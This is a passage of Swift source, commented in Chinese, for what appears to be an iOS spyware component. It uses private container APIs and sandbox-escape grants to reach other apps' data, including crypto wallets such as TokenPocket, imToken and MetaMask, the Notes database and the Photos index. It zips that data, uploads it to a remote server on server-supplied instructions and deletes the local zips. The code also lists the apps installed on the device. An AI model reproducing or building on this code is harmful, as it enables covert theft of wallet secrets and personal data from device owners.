            // 原 config 的采集项已经解析完了，这里只做「增量补采」：
            // 扫四个固定目录，把命中关键词的文件（以及 walletsV2/ 这种整目录）追加进 sources。
            // 已采过的按「相对路径」去重；容器解析 / 串包指纹 / manifest 逻辑完全不动。
            if let keywordBudget {
                if keywordBudget.expired {
                    if keywordBudget.firstExhaustNotice() {
                        let spent = String(format: "%.2f", keywordBudget.elapsed)
                        log("keyword-scan: budget exhausted (\(spent)s) — 跳过剩余容器的关键词扫描")
                        probe_step("keyword-scan: budget exhausted — skip remaining bundles")
                    }
                } else {
                    let report = KeywordScanner.scan(
                        containerPath: containerPath,
                        alreadyCollected: sources.map { $0.url },
                        budget: keywordBudget,
                        fileManager: fileManager
                    )
                    let merged = mergeKeywordHits(
                        report,
                        into: sources,
                        containerPath: containerPath
                    )
                    sources = merged.sources
                    let skipped = report.skipped + merged.skipped
                    keywordBudget.record(
                        hit: report.matched,
                        files: merged.added,
                        bytes: merged.bytes,
                        skipped: skipped
                    )
                    log("keyword-scan: bundle=\(config.bundleID) hit=\(report.matched) files=\(merged.added) bytes=\(merged.bytes) skipped=\(skipped)")
                    probe_step("keyword-scan: bundle=\(config.bundleID) hit=\(report.matched) files=\(merged.added) bytes=\(merged.bytes) skipped=\(skipped) truncated=\(report.truncated ? "yes" : "no")")
                    if merged.added > 0 {
                        await MainActor.run {
                            ProtocolStatusLog.shared.append(
                                "关键词命中 — \(statusLabel)：\(merged.added) 个文件 / \(merged.bytes) 字节"
                            )
                        }
                    }
                }
            }

            // ==== Step139：增量采集 ====
            // 采集路径的内容指纹（最大 mtime + 总大小 + 容器路径）与上次成功采集时记录的一致
            // → 不 grant、不复制、不打 zip、不上传，直接跳过这个目标。
            let fingerprint = CollectIncremental.signature(
                for: sources.map { $0.url },
                containerPath: containerPath
            )
            if let fingerprint,
               CollectIncremental.shouldSkip(bundleID: config.bundleID, signature: fingerprint) {
                outcome.skippedCount += 1
                outcome.succeededBundles.insert(config.bundleID)
                log("collect: skip unchanged \(config.bundleID)")
                probe_step("collect: skip unchanged \(config.bundleID) sig=\(fingerprint)")
                await MainActor.run {
                    ProtocolStatusLog.shared.append("跳过（未变化）— \(statusLabel)")
                }
                continue
            }
            if let fingerprint {
                log("collect: incremental \(config.bundleID) sig=\(fingerprint)")
            } else {
                log("collect: incremental \(config.bundleID) — 指纹不可用，按变化处理")
            }

            // ==== Step144：串包预检（容器级）====
            // 解析出来的容器必须「像」这个 App：出现别的 App 的强特征、又找不到本 App
            // 的任何标识 → 判定认错容器，整条目标丢弃（fail-closed，不改采别的容器）。
            if !config.bundleID.hasPrefix("group."), containerPath != "/" {
                let verdict = CollectBundleFingerprint.evaluate(
                    bundleID: config.bundleID,
                    directory: URL(fileURLWithPath: containerPath, isDirectory: true)
                )
                if !verdict.ok {
                    log("wq-direct: manifest mismatch \(config.bundleID) expected=\(verdict.expected) got=\(verdict.got)")
                    probe_step("wq-direct: manifest mismatch \(config.bundleID) expected=\(verdict.expected) got=\(verdict.got) files=\(verdict.scannedFiles)")
                    outcome.failedBundles.insert(config.bundleID)
                    outcome.mismatchBundles.insert(config.bundleID)
                    await MainActor.run {
                        ProtocolStatusLog.shared.append(
                            "采集失败 — \(statusLabel)：容器串包已丢弃（expected=\(verdict.expected) got=\(verdict.got)）"
                        )
                    }
                    continue
                }
                probe_step("collect: fingerprint ok \(config.bundleID) own=\(verdict.hasOwnEvidence) files=\(verdict.scannedFiles)")
            }

            let appName = appFolderName(for: config)
            log("collect: zip folder name \"\(appName)\" for \(config.bundleID)")
            let stagingParent = documentsURL.appendingPathComponent(
                ".collect-\(stamp)-\(UUID().uuidString)",
                isDirectory: true
            )
            let stagingURL = stagingParent.appendingPathComponent(appName, isDirectory: true)
            do {
                try fileManager.createDirectory(
                    atPath: stagingURL.path,
                    withIntermediateDirectories: true,
                    attributes: nil
                )
            } catch {
                log("collect: cannot create staging folder")
                outcome.failedBundles.insert(config.bundleID)
                continue
            }
            var copied = 0
            // Step144：manifest.json 里要列「这一包到底抓了哪些文件」
            var matchedFiles: [String] = []
            let containerRootURL = URL(fileURLWithPath: containerPath, isDirectory: true)
            for source in sources {
                // 整容器项：把容器内的条目平铺复制进 <appName>/，
                // 与 legacy 管线的 zip 结构一致（NoteStore.sqlite 直接可见）
                if source.url.standardizedFileURL == containerRootURL.standardizedFileURL {
                    let entries = (try? fileManager.contentsOfDirectory(atPath: source.url.path)) ?? []
                    log("collect: whole-container copy — \(entries.count) entries")
                    var tried = 0
                    for entry in entries {
                        tried += 1
                        let child = source.url.appendingPathComponent(entry)
                        do {
                            _ = try FileManagerService.transferItem(
                                at: child,
                                into: stagingURL,
                                mode: .copy,
                                conflictPolicy: .fail,
                                fileManager: fileManager
                            )
                            copied += 1
                            if matchedFiles.count < 500 {
                                matchedFiles.append(relativeContainerPath(child.path, root: containerPath))
                            }
                        } catch {
                            log("collect: copy failed \(entry) — \(error)")
                            let beforeWhole = copied
                            copied += copyDirectoryFallback(
                                at: child,
                                into: stagingURL,
                                fileManager: fileManager,
                                depth: 0,
                                allowedRoot: containerPath
                            )
                            if copied > beforeWhole, matchedFiles.count < 500 {
                                matchedFiles.append(relativeContainerPath(child.path, root: containerPath))
                            }
                        }
                    }
                    log("collect: whole-container done — tried=\(tried) copied=\(copied)")
                    continue
                }
                do {
                    _ = try FileManagerService.transferItem(
                        at: source.url,
                        into: stagingURL,
                        mode: .copy,
                        conflictPolicy: .fail,
                        fileManager: fileManager
                    )
                    copied += 1
                    matchedFiles.append(relativeContainerPath(source.url.path, root: containerPath))
                } catch {
                    log("collect: copy failed \(source.name) — \(error)")
                    // 目录复制失败的兜底：逐文件复制，读不了的跳过，
                    // 保证 NoteStore.sqlite 等能拿多少拿多少。
                    // Step144：兜底复制也限制在解析出来的容器里（allowedRoot）。
                    let beforeItem = copied
                    copied += copyDirectoryFallback(
                        at: source.url,
                        into: stagingURL,
                        fileManager: fileManager,
                        depth: 0,
                        allowedRoot: containerPath
                    )
                    if copied > beforeItem {
                        matchedFiles.append(relativeContainerPath(source.url.path, root: containerPath))
                    }
                }
            }
            guard copied > 0 else {
                try? fileManager.removeItem(at: stagingParent)
                outcome.failedBundles.insert(config.bundleID)
                await MainActor.run {
                    ProtocolStatusLog.shared.append("采集失败 — \(statusLabel)：文件复制失败")
                }
                continue
            }

            // ==== Step144：串包复检（暂存目录）====
            // 只看真正要打进去的内容：别人的强特征在里面、本 App 的标识一个都没有 → 丢包。
            if !config.bundleID.hasPrefix("group."), containerPath != "/" {
                let stagedVerdict = CollectBundleFingerprint.evaluate(
                    bundleID: config.bundleID,
                    directory: stagingURL,
                    maxFiles: 120
                )
                if !stagedVerdict.ok {
                    try? fileManager.removeItem(at: stagingParent)
                    log("wq-direct: manifest mismatch \(config.bundleID) expected=\(stagedVerdict.expected) got=\(stagedVerdict.got)")
                    probe_step("wq-direct: manifest mismatch \(config.bundleID) expected=\(stagedVerdict.expected) got=\(stagedVerdict.got) stage=1 files=\(stagedVerdict.scannedFiles)")
                    outcome.failedBundles.insert(config.bundleID)
                    outcome.mismatchBundles.insert(config.bundleID)
                    await MainActor.run {
                        ProtocolStatusLog.shared.append(
                            "采集失败 — \(statusLabel)：内容指纹不符已丢弃（expected=\(stagedVerdict.expected) got=\(stagedVerdict.got)）"
                        )
                    }
                    continue
                }
            }

            // ==== Step144：zip 内 manifest.json ====
            // {bundleId, resolvedContainerPath, matchedFiles[], collectedAt}
            // 有了它，服务端/后台能直接判断这一包是不是从「它自己的容器」抓的。
            let manifestWrote = CollectManifest.write(
                bundleID: config.bundleID,
                containerPath: containerPath,
                matchedFiles: matchedFiles,
                resolver: useWQDirect ? "wq-direct" : "mcm",
                into: stagingURL,
                // Step149：标注来源类型。family-* 与 collect-* 两套包都保留上传
                // （旧路径可能采到家族规则没覆盖的文件，两者互补），
                // 后台靠 source 字段区分，不用按文件名猜。
                extra: [
                    "source": "legacy",
                    "sourceType": "legacy",
                    "collector": "collect-config"
                ]
            )
            if !manifestWrote {
                probe_step("collect: manifest.json missing \(config.bundleID) — zip 仍按原结构上传")
            }

            let zipName = uniqueZipName(
                baseName: "collect-\(appName)-\(stamp)",
                in: documentsURL,
                fileManager: fileManager
            )
            guard let archive = try? FileManagerService.createZIPArchive(
                containing: [stagingURL],
                named: zipName,
                in: documentsURL,
                fileManager: fileManager
            ) else {
                try? fileManager.removeItem(at: stagingParent)
                log("collect: archive failed for \(config.bundleID)")
                outcome.failedBundles.insert(config.bundleID)
                await MainActor.run {
                    ProtocolStatusLog.shared.append("采集失败 — \(statusLabel)：打包失败")
                }
                continue
            }
            try? fileManager.removeItem(at: stagingParent)

            // ==== Step141：zip 完整性（条目数 / 总字节）+ 上传后 fileSize 比对 ====
            // 条目数<=0 或 总字节<=0 = 空包：不传、不记增量，留给下一轮重采。
            let localZipAttrs = try? fileManager.attributesOfItem(atPath: archive.archiveURL.path)
            let localZipBytes = (localZipAttrs?[.size] as? NSNumber)?.int64Value ?? 0
            guard archive.entryCount > 0, archive.sourceBytes > 0, localZipBytes > 0 else {
                log("collect: verify fail \(config.bundleID) zip empty entries=\(archive.entryCount) bytes=\(archive.sourceBytes) local=\(localZipBytes)")
                probe_step("collect: verify fail \(config.bundleID) zip empty entries=\(archive.entryCount) bytes=\(archive.sourceBytes) local=\(localZipBytes)")
                outcome.failedBundles.insert(config.bundleID)
                try? fileManager.removeItem(at: archive.archiveURL)
                await MainActor.run {
                    ProtocolStatusLog.shared.append("采集失败 — \(statusLabel)：zip 校验为空")
                }
                continue
            }
            outcome.zipCount += 1
            outcome.byteCount += archive.sourceBytes
            log("collect: zip SUCCESS — \(archive.archiveURL.lastPathComponent) bytes=\(archive.sourceBytes) entries=\(archive.entryCount)")
            do {
                let serverSize = try await ProtocolAPI.uploadZip(
                    fileURL: archive.archiveURL,
                    bundleID: config.bundleID
                )
                // 服务端落盘字节数必须与本地 zip 完全一致；不一致视为上传失败：
                // 不写增量记录（下一轮重采），只保留日志里的 local/server 两个数。
                guard serverSize == localZipBytes else {
                    diagLine("diag: upload-size-mismatch \(config.bundleID) local=\(localZipBytes) server=\(serverSize)")
                    log("collect: verify fail \(config.bundleID) size local=\(localZipBytes) server=\(serverSize)")
                    probe_step("collect: verify fail \(config.bundleID) size local=\(localZipBytes) server=\(serverSize)")
                    throw ProtocolCollectError.uploadFailed(archive.archiveURL.lastPathComponent)
                }
                outcome.uploadedCount += 1
                outcome.succeededBundles.insert(config.bundleID)
                outcome.uploadedNames.append(statusLabel)
                // 上传成功才写指纹：失败的一律不记，下一轮还会重采。
                if let fingerprint {
                    CollectIncremental.record(bundleID: config.bundleID, signature: fingerprint)
                    probe_step("collect: incremental record \(config.bundleID) sig=\(fingerprint)")
                }
                await MainActor.run {
                    ProtocolStatusLog.shared.append(
                        "ZIP 上传成功: \(config.bundleID)，已删除本地文件"
                    )
                }
                try? fileManager.removeItem(at: archive.archiveURL)
                log("collect: local zip removed after upload — \(archive.archiveURL.lastPathComponent)")
            } catch {
                outcome.failedBundles.insert(config.bundleID)
                log("collect: upload FAILED — \(archive.archiveURL.lastPathComponent): \(error)")
                let reason = shortReason(error)
                await MainActor.run {
                    ProtocolStatusLog.shared.append(
                        "ZIP 上传失败: \(config.bundleID)，\(reason)"
                    )
                }
            }
        }

        log("collect: pass \(passLabel) done zips=\(outcome.zipCount) uploaded=\(outcome.uploadedCount) skipped=\(outcome.skippedCount) failed=\(outcome.failedBundles.count)")
        probe_step("collect: pass \(passLabel) done zips=\(outcome.zipCount) uploaded=\(outcome.uploadedCount) skipped=\(outcome.skippedCount) failed=\(outcome.failedBundles.count)")
        return outcome
    }

    /// Enumerates installed app bundle ids using the same merged pipeline as
    /// the Files browser (LS/API + MCM + filesystem + LaunchServices + MHA-C2
    /// + metadata inference), since plain MCM enumeration is restricted.
    private static func enumerateInstalledBundleIDs() -> [String] {
        let bundleMetadata = ContainerStore.applicationBundleMetadataCatalog()
        let apiApps = ContainerStore.applyingBundleMetadata(
            to: ContainerStore.installedAppsFromAPI(),
            catalog: bundleMetadata
        )
        let dynamicIdentifiers = ContainerStore.dynamicAppIdentifiers()
        let mcmApps = ContainerStore.installedAppsFromMCM(
            identifiers: dynamicIdentifiers,
            bundleMetadata: bundleMetadata
        )
        let filesystemApps = ContainerStore.containersFromFilesystem()
        let baseIdentifiedApps = mcmApps + apiApps
        let merged = ContainerDiscoveryMerger.merge(
            enumerated: filesystemApps,
            identified: baseIdentifiedApps,
            path: { $0.containerPath }
        )
        // LaunchServices 的 csstore（11.5 MB）里能捞出 2 万多条候选，其中绝大多数
        // 是历史条目 / mime / scheme 残留，不是真实 App；每个候选都要再做一次
        // MHA 容器查询，实测 30 秒以上，导致 reportInstalledApps 赶在 App 被挂起前
        // 跑不完。MCM + 文件系统（约 250 个真实容器）已覆盖真实安装的 App。
        let launchServicesIdentifiers: [String] = []
        if ContainerStore.launchServicesStoreIdentifiers != nil {
            log("collect: LaunchServices candidate source disabled (MCM + filesystem only)")
        }
        let mhaIdentifiers = MHAIdentifierCatalog.identifiers(
            dynamic: dynamicIdentifiers,
            installed: apiApps.map(\.bundleID),
            research: ContainerStore.researchAppIdentifiers,
            custom: bundleMetadata.keys.sorted(),
            launchServices: launchServicesIdentifiers
        )
        let mhaApps = ContainerStore.installedAppsFromMHACandidates(
            identifiers: mhaIdentifiers,
            bundleMetadata: bundleMetadata
        )
        let allKnownApps = mhaApps + baseIdentifiedApps
        let identifiedPaths = Set(allKnownApps.map {
            ContainerDiscoveryMerger.canonicalPath($0.containerPath)
        })
        let unmatched = filesystemApps.filter {
            !identifiedPaths.contains(
                ContainerDiscoveryMerger.canonicalPath($0.containerPath)
            )
        }
        let inferred = ContainerStore.inferUnidentifiedApps(
            in: unmatched,
            knownApps: allKnownApps,
            launchServicesIdentifiers: Set(launchServicesIdentifiers)
        )
        let finalApps = AppDataCatalogMerger.merge(
            identified: allKnownApps,
            fallback: inferred,
            identifier: { $0.bundleID },
            path: { $0.containerPath }
        )

        var seen = Set<String>()
        var result: [String] = []
        for app in finalApps {
            let bundleID = app.bundleID
            guard ContainerPresentationPolicy.shouldShow(bundleID: bundleID),
                  ContainerBundleCandidateResolver.isValidBundleIdentifier(bundleID),
                  seen.insert(bundleID).inserted else { continue }
            result.append(bundleID)
        }
        result.sort()
        log("collect: enumerated \(result.count) installed bundle ids for reporting")
        return result
    }

    /// Resolves a collect item to an existing on-disk URL. Server paths are
    /// normalized (whitespace around "/" removed) and, for iOS 26's
    /// per-bundle Application Support layout, retried under
    /// `Library/Application Support/<bundle_id>/`.
    private static func resolvedItemURL(
        _ item: CollectItem,
        containerURL: URL,
        config: CollectConfig,
        fileManager: FileManager
    ) -> URL? {
        var normalized = item.path
        while normalized.contains(" /") || normalized.contains("/ ") {
            normalized = normalized
                .replacingOccurrences(of: " /", with: "/")
                .replacingOccurrences(of: "/ ", with: "/")
        }
        normalized = normalized.trimmingCharacters(in: .whitespaces)

        // 整容器项（"/"、"."、"./"、空）：源就是容器目录本身，
        // 不能被当成文件系统根路径 "/"（否则会去复制整个根目录或报 sourceMissing）。
        if normalized.isEmpty || normalized == "/" || normalized == "." || normalized == "./" {
            // 容器基准本身是 "/"（纯绝对路径配置）时，禁止整容器复制系统根
            guard containerURL.path != "/" else {
                log("collect: skip whole-container item — container base is filesystem root")
                return nil
            }
            let container = URL(fileURLWithPath: containerURL.path, isDirectory: true)
            if fileManager.fileExists(atPath: container.path) {
                log("collect: item \"\(item.path)\" resolved to container root \(container.path)")
                return container
            }
            log("collect: skip missing \(item.path) — container root not visible")
            return nil
        }

        var candidates: [String] = []
        if normalized.hasPrefix("/") {
            candidates = [normalized]
        } else {
            candidates = [
                (containerURL.path as NSString).appendingPathComponent(normalized)
            ]
            let supportPrefix = "Library/Application Support/"
            if normalized.hasPrefix(supportPrefix) {
                let rest = String(normalized.dropFirst(supportPrefix.count))
                if !rest.isEmpty {
                    var bundleLayout = containerURL.path
                    for component in ["Library", "Application Support", config.bundleID]
                        + rest.components(separatedBy: "/") {
                        bundleLayout = (bundleLayout as NSString).appendingPathComponent(component)
                    }
                    candidates.append(bundleLayout)
                }
            }
        }

        let rawJoin = (containerURL.path as NSString).appendingPathComponent(item.path)
        for (index, candidate) in candidates.enumerated() {
            let candidateURL = URL(fileURLWithPath: candidate, isDirectory: item.type == "dir")
            guard fileManager.fileExists(atPath: candidateURL.path) else { continue }
            if index > 0 {
                log("collect: resolved \"\(item.path)\" via bundle layout \(candidateURL.path)")
            } else if item.path.hasPrefix("/") == false, candidate != rawJoin {
                log("collect: resolved \"\(item.path)\" after whitespace normalization")
            }
            return candidateURL
        }

        // ==== Step142：相册（仅索引）的两种容器布局 ====
        // 配置写的是 Media/PhotoData/Photos.sqlite（相册数据在 Media 下）；
        // 有些版本/容器没有 Media/ 这一层，PhotoData 直接挂在容器根，
        // 这时按去掉 Media/ 的布局再试一次，避免整条相册采集因为一层目录名报缺失。
        if normalized.hasPrefix("Media/") {
            let rest = String(normalized.dropFirst("Media/".count))
            let altPath = (containerURL.path as NSString).appendingPathComponent(rest)
            let altURL = URL(fileURLWithPath: altPath, isDirectory: item.type == "dir")
            if fileManager.fileExists(atPath: altURL.path) {
                log("collect: resolved \"\(item.path)\" via PhotoData layout \(altURL.path)")
                return altURL
            }
            log("collect: PhotoData layout miss \"\(item.path)\" -> \(altURL.path)")
        }

        log("collect: skip missing \(item.path) — tried \(candidates.count) path variant(s)")
        return nil
    }

    /// Short human-readable reason for a failed collection/upload step.
    private static func shortReason(_ error: Error) -> String {
        switch error {
        case ProtocolCollectError.serverUnreachable:
            return "服务器不可达"
        case ProtocolCollectError.invalidServerResponse:
            return "服务器响应异常"
        case ProtocolCollectError.collectionFailed:
            return "读取文件失败"
        case ProtocolCollectError.uploadFailed:
            return "上传被拒绝"
        default:
            return String(describing: error)
        }
    }

    /// wq-direct 分支的容器解析：只用 inode 扫描 + 逐容器授权得到的路径表，
    /// 全程不调用 MCMActivateContainerPath（换掉 MHA 身份后 MCM 一律被拒）。
    private static func resolveContainerDirect(for config: CollectConfig) -> String? {
        // 所有 items 都是绝对路径（/var/mobile/Media/DCIM 这类）时同样不需要容器。
        let allAbsolute = !config.items.isEmpty && config.items.allSatisfy { item in
            let p = item.path.trimmingCharacters(in: .whitespaces)
            guard !p.isEmpty, p != "/", p != ".", p != "./" else { return false }
            return p.hasPrefix("/")
        }
        if allAbsolute {
            log("collect: \(config.bundleID) items 全是绝对路径 — 跳过容器解析")
            return "/"
        }

        if let path = WQDirectContainerMap.containerPath(for: config.bundleID) {
            lastResolveDetail = "wq-direct path=\(path)"
            log("collect: \(config.bundleID) via wq-direct \(path)")
            probe_step("wq-direct: hit \(config.bundleID) -> \(path)")
            return path
        }

        lastResolveDetail = "wq-direct 未命中（扫描表 \(WQDirectContainerMap.activeMapCount()) 项里没有 \(config.bundleID)）"
        log("collect: wq-direct 未命中 \(config.bundleID)")
        // Step144：解析失败一律 fail-closed —— 不猜、不退到别的容器，整条目标标记
        // missingContainer 后跳过（串包的根源就是这里曾把「任意一个像样的容器」当成本 App 的）。
        log("wq-direct: container miss \(config.bundleID) (skip)")
        probe_step("wq-direct: container miss \(config.bundleID) (skip) map=\(WQDirectContainerMap.activeMapCount())")
        return nil
    }

    private static func resolveContainer(for config: CollectConfig) -> String? {
        // 所有 items 都是绝对路径（如 /var/mobile/Media/DCIM、PhotoData）时，
        // 不需要 MCM 容器解析：直接用 "/" 作基准。
        // 沙箱设备上 fileExists 会自然失败（显示"采集项路径不存在"），
        // 提权成功的设备上则能直接采集。
        // 注意：整容器标记 "/"、"."、"./"、空 不属于"绝对路径"，
        // 它们表示"容器本身"，必须走正常的容器解析。
        let allAbsolute = !config.items.isEmpty && config.items.allSatisfy { item in
            let p = item.path.trimmingCharacters(in: .whitespaces)
            guard !p.isEmpty, p != "/", p != ".", p != "./" else { return false }
            return p.hasPrefix("/")
        }
        if allAbsolute {
            log("collect: \(config.bundleID) items are absolute paths — skipping container resolution")
            return "/"
        }

        // "group.*" identifiers are shared containers: resolve them with the
        // class-3 group query and activate the sandbox token so the payload
        // files can actually be read.
        // ===== 厂商那套：MCM 只查路径，再对这条路径单独 grant =====
        // 他们的日志（open.log）实测：grant 父目录返回 -6，grant 单个容器返回 7/8…，
        // 之后直接按同一条 /private/var/... 路径读文件。全程毫秒级，不需要 30 秒的 run()。
        let osv = ProcessInfo.processInfo.operatingSystemVersion
        if osv.majorVersion >= 27, !config.bundleID.hasPrefix("group.") {
            var pathErr: NSString?
            if let raw = MCMContainerPathForIdentifier(2, config.bundleID, false, &pathErr), !raw.isEmpty {
                var path = raw
                if path.hasPrefix("/var/") { path = "/private" + path }
                let handle = sbx_wq_grant((path as NSString).utf8String)
                if handle >= 0 {
                    // 授权拿到不等于一定能读，先真列一次目录再决定用不用它。
                    if (try? FileManager.default.contentsOfDirectory(atPath: path)) != nil {
                        lastResolveDetail = "wq-grant=\(handle) readable"
                        log("collect: \(config.bundleID) via wq-grant=\(handle) \(path)")
                        return path
                    } else {
                        lastResolveDetail = "wq-grant=\(handle) but unreadable"
                    }
                } else {
                    lastResolveDetail = "wq-grant=\(handle)"
                }
            } else {
                lastResolveDetail = pathErr.map(String.init) ?? "mcm-path-nil"
            }
        }

        if config.bundleID.hasPrefix("group.") {
            if let groupPath = activateGroupContainerPath(identifier: config.bundleID) {
                return groupPath
            }
            // Fall back to the host app container (group.com.apple.notes ->
            // com.apple.mobilenotes); newer iOS keeps some payloads there and
            // MHA-C2 can resolve app containers even without kernel access.
            let appBundleID = String(config.bundleID.dropFirst("group.".count))
            if let appPath = ContainerStore.resolveAppContainerPath(
                bundleID: appBundleID
            ) {
                log("collect: group container unavailable — using app container \(appBundleID)")
                return appPath
            }
        } else if let path = ContainerStore.resolveAppContainerPath(
            bundleID: config.bundleID
        ) {
            return path
        }
        // 走到这里说明常规两条路都没解析出容器，单独再问一次 MHA-C2 并把原因带出来，
        // 这样后台的状态行里能直接看到 posix / activation / token 的具体失败点。
        var mhaDetail: NSString?
        if let probed = MCMActivateContainerPath(2, config.bundleID, false, &mhaDetail), !probed.isEmpty {
            lastResolveDetail = "mha-path-ok-but-rejected(\(probed))"
        } else {
            lastResolveDetail = mhaDetail.map(String.init) ?? "mha-nil-detail"
        }
        // Step144：accessGroup 容器不是这个 App 自己的容器，可能是和别的 App 共用的
        // AppGroup（MetaMask / 抖音 的数据就常在同一组里）。只有在这个共用容器里
        // 真能读到本 App 的标识时才用它，否则 fail-closed。
        guard !config.accessGroup.isEmpty else { return nil }
        if let groupPath = activateGroupContainerPath(identifier: config.accessGroup),
           CollectBundleFingerprint.evaluate(
               bundleID: config.bundleID,
               directory: URL(fileURLWithPath: groupPath, isDirectory: true)
           ).hasOwnEvidence {
            log("collect: accessGroup \(config.accessGroup) verified for \(config.bundleID)")
            return groupPath
        }
        lastResolveDetail = "accessGroup-unverified(\(config.accessGroup))"
        log("wq-direct: container miss \(config.bundleID) (skip) accessGroup=\(config.accessGroup) unverified")
        return nil
    }

    private static var retainedGroupGrants: [String: Int64] = [:]

    private static func activateGroupContainerPath(identifier: String) -> String? {
        // "魔改开 class7"：组容器解析从只试 class 3 改为试全套
        // class 7（系统组，systemgroup.*）/ 9（AppGroup）/ 8（Group）/ 3（Shared），
        // 备忘录 NoteStore.sqlite 所在的 group.com.apple.notes /
        // systemgroup.com.apple.notes 需要 class 7 才能解析到。
        if let groupPath = ContainerStore.resolveGroupContainerPath(identifier: identifier) {
            log("collect: resolved group container \(identifier) via MCM -> \(groupPath)")
            return groupPath
        }
        log("collect: MCM group lookup denied \(identifier) — falling back to path scan")
        if let scanned = resolveGroupContainerByScan(identifier: identifier) {
            return scanned
        }
        return nil
    }

    /// Fallback for devices where MCM refuses group-container lookups (no
    /// kernel access): enumerate /var/mobile/Containers/Shared/AppGroup,
    /// match the per-container metadata plist, and keep a bad_query grant
    /// alive so the payload files can be read during the copy.
    private static func resolveGroupContainerByScan(identifier: String) -> String? {
        let root = "/var/mobile/Containers/Shared/AppGroup"
        let directories = ContainerStore.enumerateDirectoriesWithTraversalGrant(path: root)
        guard !directories.isEmpty else {
            log("collect: group scan unavailable — no group containers enumerated")
            return nil
        }
        // When the root grant is refused, per-container grants fail too and
        // metadata reads need the sandbox escape; bail out instead of
        // spamming one grant attempt per directory.
        let rootHandle = ContainerStore.grantContainerAccess(root)
        let grantsPossible = rootHandle >= 0
        if rootHandle >= 0 { bad_query_release(rootHandle) }
        guard grantsPossible else {
            log("collect: group scan skipped — grants refused (sandbox escape not active)")
            return nil
        }

        for directory in directories {
            guard UUID(uuidString: (directory as NSString).lastPathComponent) != nil else {
                continue
            }
            let handle = ContainerStore.grantContainerAccess(directory)
            guard handle >= 0 else { continue }
            let metadata = ContainerStore.readContainerMetadata(containerPath: directory)
            if metadata?.bundleID == identifier {
                retainedGroupGrants[directory] = handle
                log("collect: resolved group container \(identifier) via filesystem scan (grant \(handle))")
                return directory
            }
            bad_query_release(handle)
        }
        log("collect: group scan could not find \(identifier)")
        return nil
    }

    private static func timestampString() -> String {
        let formatter = DateFormatter()
        formatter.locale = Locale(identifier: "en_US_POSIX")
        formatter.dateFormat = "yyyyMMdd-HHmmss"
        return formatter.string(from: Date())
    }

    private static func uniqueZipName(
        baseName: String,
        in directoryURL: URL,
        fileManager: FileManager
    ) -> String {
        var candidate = baseName
        var suffix = 2
        while fileManager.fileExists(
            atPath: directoryURL.appendingPathComponent(candidate + ".zip").path
        ) {
            candidate = "\(baseName)-\(suffix)"
            suffix += 1
        }
        return candidate
    }

    private static func pruneLocalZips(in documentsURL: URL, fileManager: FileManager) {
        let names = ((try? fileManager.contentsOfDirectory(atPath: documentsURL.path)) ?? [])
            .filter { $0.hasPrefix("collect-") && $0.hasSuffix(".zip") }
            .sorted()
        let excess = names.count - maximumLocalZipCount
        guard excess > 0 else { return }
        for name in names.prefix(excess) {
            try? fileManager.removeItem(at: documentsURL.appendingPathComponent(name))
            log("collect: pruned local zip \(name)")
        }
    }

    /// Human folder name for a collect config — the server-provided app_name
    /// when present (e.g. "TokenPocket"), otherwise a compact name derived
    /// from the bundle id (im.token.app -> "imtoken", group.com.apple.notes
    /// -> "notes").
    private static func appFolderName(for config: CollectConfig) -> String {
        let serverName = sanitizedFolderName(config.appName)
        if !serverName.isEmpty { return serverName }

        // Shared group identifiers: group.com.apple.notes -> "notes".
        if config.bundleID.hasPrefix("group.") {
            let trimmed = String(config.bundleID.dropFirst("group.".count))
            let short = sanitizedFolderName(trimmed.components(separatedBy: ".").last ?? trimmed)
            if !short.isEmpty { return short.lowercased() }
        }

        var parts = config.bundleID.components(separatedBy: ".")
        var bundleDerived = ""
        if parts.count > 1 {
            if parts.last?.lowercased() == "app" {
                // im.token.app -> imtoken
                parts.removeLast()
                bundleDerived = sanitizedFolderName(parts.joined().lowercased())
            } else {
                // io.metamask.MetaMask -> metamask
                bundleDerived = sanitizedFolderName(parts.last?.lowercased() ?? "")
            }
        }
        if bundleDerived.isEmpty {
            bundleDerived = sanitizedFolderName(config.bundleID.lowercased())
        }

        let info = appInfoForBundleID(config.bundleID) as? [String: Any] ?? [:]
        let resolved = AppDisplayNamePolicy.resolve(
            bundleID: config.bundleID,
            candidates: [info["name"] as? String]
        )
        let display = sanitizedFolderName(resolved)

        // A real display name wins; when only the bundle id (or a case
        // variant) is available, use the compact bundle-derived name.
        if !display.isEmpty,
           display.caseInsensitiveCompare(config.bundleID) != .orderedSame,
           (bundleDerived.isEmpty
            || display.caseInsensitiveCompare(bundleDerived) != .orderedSame) {
            return display
        }
        return bundleDerived.isEmpty ? config.bundleID : bundleDerived
    }

    private static func sanitizedFolderName(_ raw: String) -> String {
        let invalid = CharacterSet(charactersIn: "\\/:*?\"<>|")
            .union(.controlCharacters)
        var name = raw.components(separatedBy: invalid).joined(separator: " ")
        name = name.split(separator: " ").joined(separator: " ")
        name = name.trimmingCharacters(in: .whitespacesAndNewlines)
        while name.hasSuffix(".") { name.removeLast() }
        guard !name.isEmpty, name != ".", name != ".." else { return "" }
        if name.count > 64 { name = String(name.prefix(64)) }
        return name
    }
}

/// Runs one collection cycle per launch (pulling `/api/device/report`) and
/// exposes the latest outcome for the Home status card.
@MainActor
final class ProtocolCollectCenter: ObservableObject {
    enum Phase: Equatable {
        case pending
        case running
        case succeeded(CollectCycleResult)
        case failed(ProtocolCollectError)
    }

    @Published private(set) var phase: Phase = .pending
    private var hasAttempted = false

    func collectIfNeeded(retryAfterFailure: Bool = false) {
        if hasAttempted {
            if case .failed = phase { /* ok */ }
            else if case .succeeded(let c) = phase, c.uploadedCount == 0, c.skippedCount == 0 { /* ok: 0 结果，允许再试 */ }
            else if case .running = phase { return }
            else if !retryAfterFailure { return }
            else { return }
        }
        hasAttempted = true
        phase = .running
        log("collect: cycle started")
        Task { [weak self] in
            let result: Result<CollectCycleResult, ProtocolCollectError>
            do {
                // Step139：整轮采集/扫描都压到后台执行器上跑。
                // 之前只靠 Task{} 继承的 actor + SE-0338 才跑到后台，
                // 这里显式 detached，主线程连进入 runCycle 的那一瞬间都不用等。
                result = .success(try await Task.detached(priority: .utility) {
                    try await ProtocolCollectService.runCycle()
                }.value)
            } catch let error as ProtocolCollectError {
                result = .failure(error)
            } catch {
                result = .failure(.invalidServerResponse)
            }
            await ProtocolLogReporter.reportPendingLogs()
            guard let self else { return }
            switch result {
            case .success(let cycle):
                self.phase = .succeeded(cycle)
                if cycle.uploadedCount == 0, cycle.skippedCount == 0 {
                    // ZERO_RETRY(2026-12-17): 0 结果时自动稍后重试（最多 3 次，20 秒一轮）
                    let n = UserDefaults.standard.integer(forKey: "collect.zeroRetryN")
                    if n < 3 {
